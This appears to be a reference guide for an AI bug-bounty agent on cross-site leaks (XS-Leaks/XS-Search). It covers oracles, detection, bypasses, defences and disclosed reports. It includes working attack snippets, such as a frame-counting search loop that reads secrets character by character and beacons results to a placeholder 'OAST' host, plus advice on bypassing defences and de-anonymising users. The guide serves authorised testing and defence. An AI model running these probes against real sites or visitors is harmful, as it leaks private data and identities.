---
name: xs_leaks
description: Cross-site leaks (XS-Leaks, XS-Search) — frame counting, onload/onerror and status oracles, cache probing, timing, history.length, redirect/navigation detection, CORB/ORB, COOP/COEP/CORP, postMessage leaks, search-endpoint oracles, and the defences (SameSite, COOP, Fetch Metadata) that decide exploitability
---

# Cross-Site Leaks (XS-Leaks / XS-Search)

The Same-Origin Policy stops an attacker page from **reading** a victim-site
response, but not from observing **side effects** of requesting it with the
victim's cookies: did it load, how many frames did it create, how long did it
take, was it cached, where did it redirect. An XS-Leak turns one such side
effect into a 1-bit **oracle** (state A vs state B). Chain enough bits and you
read private data (XS-Search) or learn who the visitor is.

It is real when (a) a state-dependent URL (SD-URL) exists that answers
differently depending on a **secret about the logged-in victim**, (b) the victim's
cookies are actually sent from the attacker origin, and (c) the oracle is
reliable in a current browser. It is noise when the "secret" is public, when
the victim state is only login yes/no on a site where that is already
public, or when the leak works only in a browser configuration nobody uses.

## Attack surface

- **Search / filter / autocomplete endpoints** that reflect the victim's private data count or presence: `/search?q=`, `/inbox?filter=`, `/api/items?owner=me&q=`, admin user lookups. Prefix/substring queries make this a character-by-character reader (XS-Search).
- **Existence/ownership endpoints**: `/users/<name>`, `/projects/<id>`, `/invoice/<id>`, `/files/<id>/download`. 200 for members, 403/404 for others = a membership/ownership oracle.
- **Resources shared privately with specific users** (images, video, audio, PDFs, avatars, attachments). The URL loads only for the intended viewer: de-anonymises the visitor ("leaky resources").
- **Pages whose frame count, redirect target, or cacheability depends on state**: "welcome back" vs login page, onboarding steps, paywalled vs full article, per-role dashboards.
- **Pages with `X-Frame-Options`/`frame-ancestors` that vary by state** (error pages often omit it while real pages set it).
- **Download endpoints** (`Content-Disposition: attachment`) vs inline pages: the browser's behaviour differs per state.
- **postMessage senders** that broadcast to `*` or to any opener/parent (see `postmessage_and_window_attacks`).
- **Cacheable authenticated responses** (missing `Cache-Control: private`, `Vary: Cookie`) leak across navigations.

## Detection

### Step 0: find an SD-URL (this is where the bug is)

Use two sessions (victim-like A, other B) plus an unauthenticated one. For each
candidate GET endpoint, diff everything observable, not just the body:

| Compare between states | Oracle it feeds |
|---|---|
| Status class (2xx vs 4xx/5xx) | `onload`/`onerror` on `<script>`, `<link rel=stylesheet>`, `<img>`, `<audio>`, `<video>`, `<object>` |
| `Content-Type` / `nosniff` / `Content-Disposition` | script/css/img load success, download detection, ORB/CORB |
| Redirect target (`Location`) | redirect detection (`fetch redirect:manual`, CSP, `history.length`, cache) |
| Number of frames in the document | `window.length` frame counting |
| `X-Frame-Options` / `frame-ancestors` / COOP | whether the frame loads, popup `opener` behaviour |
| Response size / time | timing, `Content-Length` via cache/network tricks |
| `Cache-Control`/ETag | cache probing |
| Set-Cookie / extra requests triggered | connection pool, cache side effects |

If a difference exists only when logged in vs logged out, it is login detection
(low value alone). If it differs between **two logged-in users** (owner vs
non-owner, member vs outsider, has-results vs no-results) it is a real
information leak.

### Oracles: probe → signal

| Oracle | Probe (attacker page) | What distinguishes states |
|---|---|---|
| Event handlers | `<script src=U onload=a() onerror=b()>` (also `<link rel=stylesheet>`, `<img>`, `<audio>`, `<video>`, `<object data=U>`) | success vs error event. For `<script>` and `<link>` the response MUST pass the type/ORB checks; for `<img>` it must be a real image. JSON/HTML 200 on a `<script>` tag still fires `onload` (it parses as a script and throws a separate error) while 4xx fires `onerror` |
| Frame counting | `w=window.open(U); setTimeout(()=>log(w.length),500)` or `iframe.contentWindow.length` | `window.length` = number of child frames. Readable cross-origin. Works when state changes the number of `<iframe>`s on the page |
| Navigation / status | `iframe.onload` count while navigating; `<object>` fallback content (object renders fallback when status is 4xx/5xx) | scriptless variant, works without JS |
| `history.length` | `w=window.open(U); … w.location='about:blank'; history.length` after navigating a same-tab frame/iframe | number of navigations (redirects add entries) — detects extra redirects. In Chrome iframe navigations add to the top `history.length` |
| Cache probing | request `U` with `cache:'force-cache'`/`only-if-cached` (fetch `mode:'no-cors'`), or `fetch(U,{cache:'only-if-cached',mode:'same-origin'})` is blocked cross-origin; use timing on a second load, or `<img>` + `performance.getEntries` | whether a victim resource is cached = the victim visited it. **Chrome and Firefox partition the HTTP cache by top-level site**, so only works for same-site attackers (sibling subdomain) or when attacker page is the one that cached it |
| Timing (network) | `performance.now()` around `fetch(U,{mode:'no-cors',credentials:'include'})` or `<script>` load; Resource Timing `responseEnd-startTime` | state with more work/larger body takes longer. Needs many samples; report the statistics |
| Timing (execution/JS) | `<script src=U>` blocking time; busy-loop contention (Event-loop blocking via a same-process page) | heavy server-side state vs light state |
| Redirect detection | `fetch(U,{redirect:'manual',mode:'no-cors'})` gives `opaqueredirect` for any redirect (cross-origin or not); CSP `connect-src`/`form-action` violation events (`securitypolicyviolation` gives `blockedURI` of the **redirect target**) | is there a redirect and where to. The CSP violation event leaks the post-redirect origin/URL (Chrome reveals the full URL for same-origin redirect chains only partially; test) |
| Download detection | iframe/`window.open` of `U` then check whether the frame navigated (`onload`/`history.length`, `w.closed`) | `Content-Disposition: attachment` vs inline |
| `X-Frame-Options` / CSP frame-ancestors | `iframe.onload` fires (even on a blocked frame in some browsers) vs not; Chromium fires `load` for blocked frames, Firefox does not | state-dependent framing headers |
| COOP / `window.opener` | `w=window.open(U); setTimeout(()=>log(w.closed, w.length, w.opener))`; `w.frames[0]` access throws for COOP-isolated | COOP differs per state (e.g. logged-out marketing page vs app) |
| Connection pool | saturate the browser's global socket limit (Chrome: 256 sockets, 6 per host) with hanging requests to attacker hosts, then time a request to a controlled endpoint while victim request is pending | slow vs fast response, no cookie needed; advanced, noisy |
| ID attribute / scroll-to-text | `#:~:text=secret` (text fragment) on a `window.open`/iframe nav, then observe `blur`/`focus`/scroll side effects; or navigating to `#id` and checking whether `onblur` fires on the opener | does an element/id/text exist on the page (note: text fragment needs user activation and top-level navigation) |
| postMessage leaks | listen for `message` on the attacker page after opening/framing `U`; or count messages posted to `window.opener` | state-dependent broadcasts, ready-signals, or `origin: '*'` payloads |
| Error message leaks | `window.onerror` sanitised cross-origin; but `<script>` + `onerror` only gives a generic signal | only if script content is cross-origin-readable (JSONP, CORS-enabled) |
| CORB/ORB side channel | `<img src=U>` of a JSON/HTML response: opaque, blocked body but `onerror` | what the browser blocks tells MIME + status class |

### False-positive checks (do all)

1. Test with **three** states (victim, other user, logged-out). A leak that
   separates only "logged in" from "logged out" is login detection, not a
   user-specific leak.
2. Run **randomized interleaved trials** (≥ 30 per state, alternate order,
   fresh browser context each time). Report mean/stdev for timing oracles;
   a signal inside noise is not a finding.
3. Confirm that the cookies are sent: check the `Set-Cookie` `SameSite` value
   (see Defences). `Lax` blocks cookies on cross-site subresource loads and
   iframes; only top-level GET navigations (`window.open`, `<a>`) carry them.
4. Confirm in a **current Chrome and Firefox**; state the version. Safari ITP
   and Firefox TCP/dFPI change the cache and cookie story.
5. Verify the oracle works against a **real private datum**, not only against
   a toy endpoint you created.

## Exploitation and escalation

### Login / identity detection (cheap, low severity alone)

```html
<script>
const U='https://target.com/api/me.js';   // 200 when logged in, 401 when not
const s=document.createElement('script');
s.src=U; s.onload=()=>report('logged-in'); s.onerror=()=>report('anon');
document.head.appendChild(s);
function report(v){navigator.sendBeacon('https://OAST/'+v)}
</script>
```

### De-anonymisation (leaky resource)

Find a private resource only the target user can load (an image shared to a
specific account, a profile page, `https://<user>.target.com/all`). The attacker
uploads/shares content to **a candidate victim**, then probes it from a hostile
page: `onload` means the visitor IS that user. Scriptless variants use
`<object>`/`<audio>`/`<video>` fallbacks, so it works when JS is blocked.

### XS-Search (read data one bit at a time)

Needs a search endpoint over **the victim's private data**, an oracle that
distinguishes "has results" from "no results", and a way to loop queries.

```html
<script>
// frame-counting XS-Search: /search?q=<prefix> renders N result iframes
const ALPHA='abcdefghijklmnopqrstuvwxyz0123456789_-';
async function has(prefix){
  return new Promise(r=>{
    const w=window.open('https://target.com/search?q='+encodeURIComponent(prefix));
    setTimeout(()=>{const n=w.length; w.close(); r(n>0)},700);
  });
}
(async()=>{
  let known='flag{';
  while(true){
    let hit=false;
    for(const c of ALPHA){ if(await has(known+c)){known+=c;hit=true;break} }
    if(!hit)break;
    navigator.sendBeacon('https://OAST/prog?'+encodeURIComponent(known));
  }
})();
</script>
```

Binary-search the alphabet (`startsWith`-style ranges) when the search supports
operators; use `q=` operators (`from:`, `-term`, `AND`) to ask more per query.
Window-opening needs user activation: bait one click, then loop with `iframe`
(if framing is allowed) or reuse the opened window (`w.location=...`).

Error-event variant (when state flips a status code):

```js
function probe(u){return new Promise(r=>{
 const s=document.createElement('script'); s.src=u;
 s.onload=()=>r(1); s.onerror=()=>r(0); document.body.append(s)})}
```

### Timing amplification

When the server does extra work for matches, make the oracle bigger instead
of averaging more: pad the query with expensive patterns (many `OR` terms,
long regex alternatives), or use a **ReDoS/inflation** oracle to turn tiny
differences into seconds. Remove the network noise by comparing two requests
in the same task and using `performance.now()` differences (not absolute
time). Cap the finding at what you can reproduce with statistics.

### Cache probing

`fetch(U,{mode:'no-cors',cache:'force-cache'})` followed by timing tells if `U`
was cached. Mostly dead cross-site since cache partitioning, but live for:
sibling subdomains of the same site, resources the attacker page itself makes
the victim cache, service-worker caches, and browsers/versions without
partitioning. Also **"cache" as a write channel**: if `U` is cacheable without
`Vary: Cookie`, the victim's response can be served to the attacker's session
(see `cache_poisoning`) which is a direct disclosure, not an XS-Leak.

### Chains to higher impact

- **XS-Search + CSRF token endpoint**: leak part of the token space, or leak the
  presence of a secret invitation/reset email in the inbox and phish with that
  knowledge (low).
- **De-anonymisation + targeted phishing/exploit**: confirm the visitor is user X
  before serving the payload (high value for journalists/dissidents programs).
- **Frame-count/redirect oracle + login CSRF**: learn which of several accounts
  is active.
- **XS-Leak to bypass SameSite=Lax**: top-level `window.open` GETs carry Lax
  cookies; every state-changing GET is also a CSRF (see `csrf`).
- **Leak the CSP-nonce or token via timing/length**: rare; mostly via CSS (see
  `css_injection`) instead.

## Bypasses

- **`SameSite=Lax` default**: use top-level navigations (`window.open`, form GET, `<a>`) rather than subresource loads. Lax cookies are sent on these. `Lax+POST`: cookies without an explicit `SameSite` attribute are sent on top-level cross-site **POST** within 2 minutes of being set (Chrome "Lax+POST" grace period).
- **`X-Frame-Options`/`frame-ancestors` block iframes**: use `window.open` (counts via `w.length`, `w.closed`, history). COOP-isolated popups lose the reference, so use frames when COOP is on.
- **No script allowed (CSP on the attacker page does not matter, but a sandboxed context may)**: scriptless `<object>`/`<img>`/`<link>` fallbacks or `loading=lazy` + `fetchpriority` timing.
- **Cache partitioning** blocks cross-site cache probes: move to a same-site attacker origin (subdomain XSS/takeover — see `subdomain_takeover`), or switch oracle.
- **Chrome Private Network Access / Fetch Metadata Resource Isolation** blocks the request at the server; check whether the server only applies it to `fetch` and not to navigations (`Sec-Fetch-Mode: navigate` + `Sec-Fetch-Dest: document` is usually allowed, and that is all `window.open` needs).
- **Opaque responses**: cross-origin `fetch(no-cors)` hides status. Use element-type-specific tags that expose status as events, or Resource Timing (`transferSize`, `encodedBodySize` are `0` without `Timing-Allow-Origin`; only the entry's existence and start/end timestamps remain, which is still a timing oracle).
- **`Cross-Origin-Resource-Policy: same-origin`/`same-site`**: blocks `<img>`/`<script>` loads, but the failure itself is the oracle if CORP is only set on one of the two states.
- **Rate limits on the victim endpoint**: the **victim's browser** makes the requests from its own IP/session; server-side per-IP limits rarely stop it, per-user limits do.
- **Randomised/obfuscated URLs**: use `<form>` GET or `window.open` with the dynamic token learned via a first leak.

## Defences and how to tell whether a leak is exploitable or blocked

| Defence | Effect on the leak | How to check quickly |
|---|---|---|
| `SameSite=Strict` | Cookie never sent cross-site, even on top-level navigation. Kills nearly all XS-Leaks from a cross-site attacker origin | `Set-Cookie` header; test from `http://127.0.0.1:8088` (cross-site to the target): does the response differ between states? |
| `SameSite=Lax` (default) | Blocks subresource/iframe cookies, still sends on top-level `GET` navigations (`window.open`, links) | repeat the oracle using `window.open` only |
| `SameSite=None; Secure` | Fully exposed (third-party cookie phase-out depends on the browser) | no protection |
| `Cross-Origin-Opener-Policy: same-origin` (on the victim page) | popup reference severed: `w.length`, `w.closed`-based oracles, `history.length` via the popup stop working | `w.length` returns `0`/throws, `w.opener===null` |
| COEP / CORP / CORS | CORP `same-origin`/`same-site` blocks cross-origin subresource loads; COEP blocks embedding of resources lacking CORP/CORS | `onerror` always fires regardless of state → blocked |
| `X-Frame-Options`/CSP `frame-ancestors` | Stops iframe-based oracles on that page, but if only the **error** state lacks the header, the framing difference is itself the oracle | compare frame load on each state |
| Fetch Metadata (`Sec-Fetch-Site`, `-Mode`, `-Dest`) resource isolation | Server rejects cross-site requests that are not navigations | request with `Sec-Fetch-Site: cross-site` via `repeat_request` returns 403 for every state → blocked; only `navigate` requests remain |
| Identical responses for both states (constant status, size, frame count, timing) | Closes the oracle | diff in step 0 shows no difference |
| `Cache-Control: no-store`, `Vary: Cookie` | Stops cache probing / cache leakage | headers |
| Cache partitioning (browser default) | Cross-site cache probing dead | only same-site attackers |
| CSRF tokens in GETs, POST-only search | Stops GET-based search oracles (can't navigate a cross-site POST with cookies under Lax) | does `GET` search work? |

Exploitable = oracle works in current Chrome/Firefox for the victim's real
cookie configuration, separates two **authenticated** states, and carries a
secret that matters. Blocked = any row above makes the states identical from
the attacker origin; say which defence and stop.

## Tooling in Baz's sandbox

- **Attacker origin**: `mkdir -p /workspace/pocs && python3 -m http.server 8088 -d /workspace/pocs`; open `http://127.0.0.1:8088/leak.html` in the Playwright browser while it holds a logged-in victim session for the target (`browser_*`). 127.0.0.1 is cross-site to the target, which is what you need. Use **two** browser contexts for victim vs other user; clear cookies between trials.
- **Collect results**: `navigator.sendBeacon` to an interactsh URL and read `interactsh-client` logs, or `fetch('http://127.0.0.1:8088/log?...')` into a tiny Python handler. Log raw timings (not just yes/no) so triage can verify the separation.
- **Probe SD-URLs with curl first**: `curl -s -o /dev/null -w '%{http_code} %{size_download} %{time_total}\n' -b 'session=A' URL` for each of the three states, repeat 20x and compare.
- **Playwright snippet for frame/timing oracles**: `browser_evaluate` the oracle JS, run trials in a loop, print the table. Use `page.on('console')` to capture.
- **Browser flags** for experiments: confirm in default Chromium first; then test the alternative in Firefox if installed (`verify-tools.sh` lists what is present). Do not weaken protections (no `--disable-web-security`) and then claim impact; the PoC must work in default settings.
- If the target must reach your content (CSS/XS-Leak with attacker-controlled injected markup), use `cloudflared tunnel --url http://localhost:8088` to get an https URL.

## Proof standard

- A PoC page, hosted on an origin that is **cross-site** to the target, which in a default browser, with a second (victim) account logged in, outputs the secret or identity. Show the three-state table (victim / other user / anon) with raw results.
- For timing and other statistical oracles: sample count, mean, stdev, and accuracy percentage (e.g. 97 of 100 trials correct) in both browsers you tested.
- State the cookie `SameSite` value and why the cookie is sent in your PoC (top-level `window.open` for Lax).
- Name the **secret learned** (membership of a private project, existence of an email, first characters of a message). "Detects login state" with no private datum is low/informative.

## Triage reality

- Programs rate XS-Leaks low to medium. They pay when a **specific, private** attribute of another user is revealed, and often close login-detection and "does this public thing exist" as informative or "by design".
- Many programs list "XS-Leaks" or "login detection" as out of scope; read the policy first.
- Response size/timing leaks on rate-limited, public endpoints are usually closed. Frame counting, status-code oracles on membership, and search XS-Search against private data are the accepted ones.
- A fix that makes both states identical (same status, same frame count, no `X-Frame-Options` difference) is what programs implement; mention it.

## Tells from disclosed reports

- **Slack: team-member de-anonymisation (jub0bs, #1068153, $250).** A cross-site leak let an attacker's page tell whether the visitor belongs to a given workspace; closed informative at first and reclassified after the team found inconsistent documentation on the invitation settings. Even a "known-feature" leak gets paid when the product's own docs promise the opposite.
- **Imgur: events-fired leak (#723175, informational).** Researchers embedded `https://<USERNAME>.imgur.com/all` and `api.imgur.com/3/larynx/history` as `<script>` tags: `onload` fired for the owner / logged-in user, `onerror` for everyone else, because the endpoint returned 2xx vs 4xx by state. Result: login detection and profile-owner de-anonymisation in Chrome and Firefox.
- **GitLab: leaky resource attack, video/audio variants (#1089914).** An image/video/audio shared privately with a user loads only for that user. HTML-only variants with `<video>`/`<audio>` (not just `<object>`) worked where the earlier object-based attack was unreliable. High severity was proposed, no bounty.
- **Imgur: frame counting (#892289).** A researcher noticed the number of child frames differed per page (`>3` normally, `1` on the upload beta page) and read `iframe.contentWindow.frames.length` cross-origin to know which page the victim was on, then chained with a clickjacking and `javascript:` XSS in the embed.
- **HackerOne: resource-timing leak (#348168).** `performance.getEntriesByType('resource')` measured `responseEnd - responseStart` for `bugs.json?text_query=...` loaded as an `<img>` from an attacker page; a 200 gave a timing, a 4xx/5xx did not, which leaked login state and approximate counts. Rated low.
- **GitLab: existence of a private project (#605608).** The response status of `POST /<group>/<project>/toggle_star.json` differed (404 with empty body vs a different error) for existing vs non-existing private projects, an enumeration oracle (low). The same pattern is usable as an XS-Leak oracle when the endpoint accepts GET or a `<form>` GET.
